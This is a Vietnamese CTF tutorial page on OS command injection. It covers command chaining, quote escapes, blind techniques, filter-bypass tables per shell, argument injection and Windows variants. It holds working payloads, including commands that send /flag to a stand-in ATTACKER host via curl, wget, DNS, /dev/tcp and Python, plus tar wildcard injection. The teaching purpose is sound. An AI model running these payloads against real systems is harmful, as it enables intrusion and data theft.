# Command Injection

Command injection (hay OS command injection) xảy ra khi ứng dụng **ghép dữ liệu của bạn vào một câu lệnh hệ điều hành** rồi chạy nó qua shell. Bạn chỉ cần nối thêm lệnh của mình vào là server chạy luôn. Đây là con đường ngắn nhất tới RCE, và trong CTF thì RCE thường đồng nghĩa với flag.

![Nối thêm lệnh vào câu lệnh của server](hinh-anh/noi-lenh.svg)

> **Môi trường đã chạy thử:** bash 5.2 và dash 0.5 trên Debian, BusyBox ash trên Alpine, PHP 8.3, Node.js 22, Python 3.12, và `cmd.exe` trên Windows 11. Mọi payload, mọi cách vượt bộ lọc trong bảng đều đã chạy trên từng shell, kết quả ghi rõ trong bảng.

## Mục lục

- [Hiểu nhanh lỗ hổng](#hiểu-nhanh-lỗ-hổng)
- [Shell nào đang chạy lệnh của bạn?](#shell-nào-đang-chạy-lệnh-của-bạn)
- [Dấu hiệu nhận biết](#dấu-hiệu-nhận-biết)
- [Phát hiện nhanh](#phát-hiện-nhanh)
- [Các cách nối lệnh](#các-cách-nối-lệnh)
- [Khi dữ liệu nằm trong dấu nháy](#khi-dữ-liệu-nằm-trong-dấu-nháy)
- [Khi không thấy kết quả](#khi-không-thấy-kết-quả)
- [Vượt bộ lọc](#vượt-bộ-lọc)
- [Chèn tham số](#chèn-tham-số)
- [Theo từng ngôn ngữ](#theo-từng-ngôn-ngữ)
- [Máy chủ Windows](#máy-chủ-windows)
- [Lấy flag](#lấy-flag)
- [Luyện tập](#luyện-tập)
- [Tham khảo](#tham-khảo)

## Hiểu nhanh lỗ hổng

Một tính năng "kiểm tra kết nối" viết bằng PHP:

```php
system("ping -c 1 " . $_GET['ip']);
```

Bạn nhập `127.0.0.1; id`, server chạy:

```bash
ping -c 1 127.0.0.1; id
```

Dấu `;` kết thúc lệnh `ping`, và `id` là lệnh thứ hai do bạn viết. Trang hiện kết quả của cả hai lệnh.

## Shell nào đang chạy lệnh của bạn?

Đây là điều mà rất nhiều bạn bỏ qua, và là lý do nhiều payload chép trên mạng "không hiểu sao không chạy".

Hàm `system()` của PHP, `os.system()` của Python, `child_process.exec()` của Node.js đều gọi **`/bin/sh`**, không phải bash. Mà `/bin/sh` trên Debian, Ubuntu là **dash**, trên Alpine là **BusyBox ash**. Kiểm thử cho thấy `system()` của image PHP chính thức chạy bằng dash.

Nhiều mẹo vượt bộ lọc nổi tiếng (`{cat,/flag}`, `$'\x20'`, `${x,,}`) **chỉ bash mới hiểu**. Vì vậy các bảng trong trang này luôn ghi rõ mẹo nào chạy trên shell nào. Khi một mẹo không ăn thua, hãy thử bọc lệnh trong `bash -c '...'` nếu máy có bash.

## Dấu hiệu nhận biết

**Tính năng hay dính:**

- Công cụ mạng: ping, traceroute, nslookup, dig, whois, "kiểm tra trang web còn sống".
- Xử lý tệp: chuyển đổi ảnh, video, PDF; nén, giải nén; đổi tên, sao lưu.
- Tải về từ URL (bên dưới thường là `curl` hoặc `wget`), `git clone` từ URL.
- Trang quản trị có nút "chạy bảo trì", "xem log", "kiểm tra dung lượng".

**Tên tham số đáng ngờ:** `ip`, `host`, `domain`, `addr`, `cmd`, `exec`, `command`, `file`, `filename`, `path`, `dir`, `target`.

**Thông báo lỗi lộ ra shell:**

| Thông báo | Shell |
|---|---|
| `sh: 1: abc: not found` | dash |
| `/bin/sh: abc: not found`, `sh: abc: not found` | BusyBox |
| `bash: abc: command not found` | bash |
| `'abc' is not recognized as an internal or external command` | `cmd.exe` của Windows |

## Phát hiện nhanh

Dùng lệnh vô hại như `id`, `whoami`, `sleep`. Đừng dùng lệnh có thể làm hỏng bài.

| Payload | Ý nghĩa |
|---|---|
| `;id` | Nối lệnh cơ bản nhất |
| `\|id` | Đưa kết quả lệnh gốc vào lệnh của bạn |
| `\|\|id` | Chạy khi lệnh gốc thất bại, nên gửi kèm một giá trị sai: `abc\|\|id` |
| `&&id` | Chạy khi lệnh gốc thành công |
| `&id` | Lệnh gốc chạy nền, lệnh của bạn chạy ngay |
| `%0aid` | Ký tự xuống dòng, có tác dụng như `;` |
| `$(id)` và `` `id` `` | Thay thế lệnh: chạy trước, kết quả chèn vào lệnh gốc |
| `';id;'` và `";id;"` | Khi dữ liệu nằm trong dấu nháy |
| `;sleep 2` | Không thấy kết quả gì? So thời gian phản hồi với `;sleep 0` |

## Các cách nối lệnh

Kết quả kiểm thử giống nhau trên bash, dash và BusyBox:

| Ký tự | Lệnh của bạn chạy khi nào |
|---|---|
| `;` | Luôn chạy, sau lệnh gốc |
| `&&` | Chỉ khi lệnh gốc **thành công** |
| `\|\|` | Chỉ khi lệnh gốc **thất bại**. Mẹo: cố tình gửi giá trị sai để lệnh gốc lỗi |
| `\|` | Luôn chạy. Kết quả lệnh gốc trở thành đầu vào, còn kết quả lệnh của bạn hiện lên trang |
| `&` | Lệnh gốc chạy nền, lệnh của bạn chạy ngay |
| Xuống dòng `%0a` | Như `;`. Rất hay vượt được bộ lọc chỉ chặn `;`, `&`, `\|` |
| `$(...)`, `` `...` `` | Chạy trước cả lệnh gốc. Không cần ký tự nối nào |

## Khi dữ liệu nằm trong dấu nháy

Ứng dụng đôi khi bọc dữ liệu trong dấu nháy: `ping -c 1 '$ip'` hoặc `ping -c 1 "$ip"`.

- **Nháy đơn `'...'`**: shell không xử lý gì bên trong, kể cả `$()` và backtick (đã kiểm thử). Bạn phải đóng nháy trước: `'; id; '`. Dấu `'` cuối cùng mở một chuỗi mới để "đỡ" dấu nháy đóng của câu lệnh gốc.
- **Nháy kép `"..."`**: `$(id)` và `` `id` `` vẫn được chạy ngay bên trong (đã kiểm thử). Không cần đóng nháy.

## Khi không thấy kết quả

Lệnh chạy nhưng trang không in kết quả ra. Thử theo thứ tự từ dễ tới khó:

**1. Ghi kết quả vào thư mục web** rồi mở bằng trình duyệt:

```bash
;cat /flag > /var/www/html/k9x2.txt
```

Đặt tên khó đoán và xoá tệp khi xong để người khác không nhặt được.

**2. Gửi dữ liệu ra ngoài** (out-of-band), nếu server ra được Internet:

```bash
;curl https://ATTACKER/$(base64 -w0 /flag)
;wget -qO- "https://ATTACKER/?d=$(base64 -w0 /flag)"
;nslookup $(od -An -tx1 /flag | tr -d ' \n' | cut -c1-60).ATTACKER
```

Dòng cuối gửi qua DNS: flag được đổi sang hex (vì tên miền không chứa được `{`, `}`, `=`), mỗi nhãn tên miền tối đa 63 ký tự nên chỉ lấy 60 ký tự đầu. Lệnh `od` có mặt ở cả Debian lẫn Alpine, còn `xxd` thì image Debian rút gọn thường không có.

Image Debian rút gọn (rất hay dùng cho bài Python) **không có cả `curl`, `wget`, `nc`**. Khi đó gửi dữ liệu bằng bash hoặc bằng chính Python (cả hai đã chạy thử):

```bash
;bash -c 'exec 3<>/dev/tcp/ATTACKER/80; printf "GET /$(base64 -w0 /flag) HTTP/1.0\r\nHost: ATTACKER\r\n\r\n" >&3'
;python3 -c "import urllib.request,base64;urllib.request.urlopen('http://ATTACKER/?d='+base64.b64encode(open('/flag','rb').read()).decode())"
```

**3. Dò từng ký tự bằng thời gian:**

```bash
;[ $(cut -c1 /flag) = F ] && sleep 2
;[ $(printf '%d' "'$(cut -c1 /flag)") -gt 77 ] && sleep 2
```

Dòng thứ hai lấy mã ASCII của ký tự đầu (`printf '%d' "'F"` in ra `70`) rồi so sánh lớn hơn, nhỏ hơn. Ghép với [script tìm kiếm nhị phân](../00-Phuong-Phap/05-Dua-Du-Lieu-Ra-Ngoai.md#script-dò-dữ-liệu-bằng-tìm-kiếm-nhị-phân), mỗi ký tự chỉ tốn khoảng 7 request. Cả hai dòng đều chạy trên bash, dash và BusyBox. Dùng độ trễ nhỏ (1 đến 2 giây) để không làm chậm server của người khác.

**4. Reverse shell**: xem [Sau khi có RCE](../00-Phuong-Phap/06-Sau-Khi-Co-RCE.md#reverse-shell).

## Vượt bộ lọc

Đọc phương pháp chung ở [Vượt bộ lọc](../00-Phuong-Phap/03-Vuot-Bo-Loc.md) trước. Các bảng dưới đây ghi kết quả kiểm thử trên ba shell: **bash**, **dash** (`/bin/sh` của Debian, Ubuntu) và **BusyBox** (`/bin/sh` của Alpine).

### Bị chặn dấu cách

| Thay bằng | bash | dash | BusyBox |
|---|---|---|---|
| `cat${IFS}/flag` | Có | Có | Có |
| `cat$IFS$9/flag` | Có | Có | Có |
| `cat</flag` | Có | Có | Có |
| Tab: `cat%09/flag` | Có | Có | Có |
| `{cat,/flag}` | Có | Không | Không |
| `X=$'\x20';cat${X}/flag` | Có | Không | Có |

`$IFS` là biến chứa các ký tự phân tách (dấu cách, tab, xuống dòng). `$9` là tham số thứ 9, luôn rỗng, chỉ dùng để ngắt tên biến: viết `$IFS/flag` thì được, nhưng `$IFSflag` sẽ bị hiểu là biến tên `IFSflag`.

### Bị chặn dấu gạch chéo

| Thay bằng | bash | dash | BusyBox |
|---|---|---|---|
| `cat ${PATH%%u*}flag` | Có | Có | Có |
| `cat $(echo . \| tr '!-0' '"-1')flag` | Có | Có | Có |
| `cat ${HOME:0:1}flag` | Có | Không | Có |

`${PATH%%u*}` cắt biến `PATH` (thường là `/usr/local/sbin:...`) từ chữ `u` đầu tiên, chỉ còn lại `/`. Lệnh `tr '!-0' '"-1'` dịch mỗi ký tự lên một bậc trong bảng mã, biến dấu `.` thành `/`.

### Bị chặn từ khoá (cat, flag...)

| Thay bằng | bash | dash | BusyBox |
|---|---|---|---|
| `c'a't /flag`, `c"a"t /flag` | Có | Có | Có |
| `c\at /flag` | Có | Có | Có |
| `c$@at /flag`, `c${x}at /flag` | Có | Có | Có |
| `/???/c[a]t /f*`, `/bin/ca? /fla?` | Có | Có | Có |
| `a=c;b=at;$a$b /flag` | Có | Có | Có |
| `echo Y2F0IC9mbGFn\|base64 -d\|sh` | Có | Có | Có |
| `echo 'galf/ tac'\|rev\|sh` | Có | Có | Có |
| `$(printf '\143\141\164') /flag` (bát phân) | Có | Có | Có |
| `$(printf '\x63\x61\x74') /flag` (hex) | Có | Không | Có |
| `$(echo CAT\|tr A-Z a-z) /flag` | Có | Có | Có |
| `x=CAT;${x,,} /flag` | Có | Không | Không |

Vài ghi chú:

- Dấu nháy, dấu `\`, biến rỗng (`$@`, `${x}`) đều bị shell xoá đi trước khi chạy, nên `c'a't` chính là `cat`. Bộ lọc so sánh chuỗi thô thì không nhận ra.
- Cẩn thận với ký tự đại diện quá rộng. Trên Debian, `/???/c?t` khớp cả `/bin/cat` lẫn `/bin/cut`, nên nội dung nhị phân của chương trình `cut` bị in ra trước flag. Hãy thu hẹp: `/???/c[a]t`.
- `Y2F0IC9mbGFn` là base64 của `cat /flag`. Cách này giấu được cả câu lệnh dài, kể cả reverse shell.

### Bị chặn ký tự nối lệnh

- Chặn `;`: dùng xuống dòng `%0a`, `&&`, `||`, `|`, `$()`, backtick.
- Chặn cả `$` và backtick: dùng ký tự nối kết hợp với dấu nháy và ký tự đại diện như các bảng trên.

## Chèn tham số

Có những bài lọc rất kỹ các ký tự nối lệnh (ví dụ dùng `escapeshellcmd()` của PHP, hay truyền lệnh dưới dạng danh sách), nhưng **bạn vẫn điều khiển được một tham số**. Nếu tham số đó bắt đầu bằng `-`, chương trình sẽ hiểu là một tuỳ chọn. Nhiều chương trình có tuỳ chọn đọc, ghi tệp hay chạy lệnh.

`escapeshellcmd()` thêm `\` trước `; | & $`... nhưng để nguyên `--output=/tmp/x` (đã kiểm thử), nên rất hay bị lợi dụng theo cách này.

| Chương trình | Tham số chèn thêm | Tác dụng |
|---|---|---|
| `tar` (GNU) | `--checkpoint=1 --checkpoint-action=exec=id` | Chạy lệnh (đã kiểm thử) |
| `find` | `-exec cat /flag ;` | Chạy lệnh (đã kiểm thử) |
| `curl` | `-o /var/www/html/s.php http://ATTACKER/s.txt` | Tải tệp về và ghi ra chỗ bạn chọn |
| `curl` | `file:///flag` hoặc `-d @/flag http://ATTACKER/` | Đọc tệp, hoặc gửi tệp ra ngoài |
| `wget` | `--post-file=/flag http://ATTACKER/` | Gửi tệp ra ngoài |
| `git` | `--upload-pack='touch /tmp/x'` khi `git clone`, `git ls-remote` | Chạy lệnh |

Các dòng `curl`, `wget`, `git` lấy từ GTFOBins, chưa chạy thử trong bộ kiểm thử của repo.

**Ký tự đại diện biến tên tệp thành tham số.** Một lệnh sao lưu kiểu `cd /upload && tar cf /tmp/backup.tar *` sẽ biến tên tệp thành tham số nếu tên tệp bắt đầu bằng `-`. Nếu bạn upload được tệp vào thư mục đó, hãy tạo ba tệp:

```text
run.sh                                  (nội dung: lệnh bạn muốn chạy)
--checkpoint=1                          (tệp rỗng)
--checkpoint-action=exec=sh run.sh      (tệp rỗng)
```

Dấu `*` được thay bằng danh sách tên tệp, và `tar` đọc hai tên cuối như tuỳ chọn, rồi chạy `run.sh`. Đã kiểm thử với GNU tar.

## Theo từng ngôn ngữ

| Ngôn ngữ | Hàm chạy qua shell (dễ dính) | Hàm không qua shell |
|---|---|---|
| PHP | `system`, `exec`, `shell_exec`, `passthru`, `popen`, `proc_open` với chuỗi, toán tử backtick | `proc_open` với mảng (từ PHP 7.4) |
| Python | `os.system`, `os.popen`, `subprocess.*(..., shell=True)` | `subprocess.run([...])` với danh sách |
| Node.js | `child_process.exec`, `execSync`, `spawn(..., {shell: true})` | `execFile`, `spawn` không có `shell` |
| Ruby | `` `...` ``, `%x(...)`, `system("chuỗi")`, `IO.popen("chuỗi")` | `system("ls", thamso)` với nhiều tham số |
| Java | Hiếm khi qua shell | `Runtime.exec(String)` tự tách theo dấu cách, không có shell |

Hai chi tiết đáng nhớ:

- **`exec()` của PHP chỉ trả về dòng cuối cùng** của kết quả (đã kiểm thử). Lệnh in nhiều dòng mà trang chỉ hiện một dòng thì nối thêm `| tr '\n' ' '` hoặc `| base64 -w0` để gộp lại.
- **Java `Runtime.exec(String)`** tách chuỗi theo dấu cách rồi chạy trực tiếp, nên `;` và `|` mất tác dụng. Mẹo kinh điển là để bash tự ghép lại:

  ```text
  bash -c {echo,BASE64_CỦA_LỆNH}|{base64,-d}|{bash,-i}
  ```

  Java truyền nguyên cụm `{echo,...}|{base64,-d}|{bash,-i}` (không có dấu cách) cho `bash -c`, và bash biến dấu ngoặc nhọn thành `echo ... | base64 -d | bash -i`. Phần bash đã kiểm thử, phần Java thì chưa.

## Máy chủ Windows

Hiếm gặp trong CTF Web nhưng nên biết. Kiểm thử với `cmd.exe` trên Windows 11:

| Mục đích | Payload | Ghi chú |
|---|---|---|
| Nối lệnh | `& whoami`, `\| whoami`, `&& whoami`, `\|\| whoami` | Ý nghĩa giống bên Linux |
| Chèn dấu mũ | `w^h^o^a^m^i` | `cmd.exe` bỏ qua dấu `^` |
| Chèn dấu nháy kép | `wh""oami` | Chỉ với chương trình bên ngoài (như `whoami.exe`), không dùng được với lệnh có sẵn của `cmd` như `ver`, `dir` |
| Lấy dấu cách | `%ProgramFiles:~10,1%` | Cắt ký tự thứ 10 của `C:\Program Files` |
| Lấy dấu `\` | `%HOMEPATH:~0,1%` | `HOMEPATH` bắt đầu bằng `\` |

Với PowerShell, nối lệnh bằng `;` và thay thế lệnh bằng `$(...)`.

## Lấy flag

Có RCE rồi thì đọc tiếp [Sau khi có RCE](../00-Phuong-Phap/06-Sau-Khi-Co-RCE.md): flag hay nằm ở đâu, chương trình `/readflag`, đọc tệp khi `cat` bị chặn, và reverse shell (các dòng trong đó đều đã chạy thử).

## Luyện tập

- [PortSwigger Web Security Academy: OS command injection](https://portswigger.net/web-security/os-command-injection) (5 lab, có cả blind với thời gian, ghi tệp và out-of-band).
- DVWA: mục Command Injection, ba mức Low, Medium, High với bộ lọc ngày càng chặt.
- OverTheWire Natas: các màn 9 và 10 (injection vào lệnh `grep`).
- Root-Me: "PHP - Command injection" và "Command injection - Filter bypass".

## Tham khảo

- [PayloadsAllTheThings: Command Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection)
- [PortSwigger: OS command injection](https://portswigger.net/web-security/os-command-injection)
- [HackTricks: Command Injection](https://hacktricks.wiki/en/pentesting-web/command-injection.html)
- [GTFOBins](https://gtfobins.org/): tuỳ chọn đọc, ghi tệp và chạy lệnh của các chương trình Linux
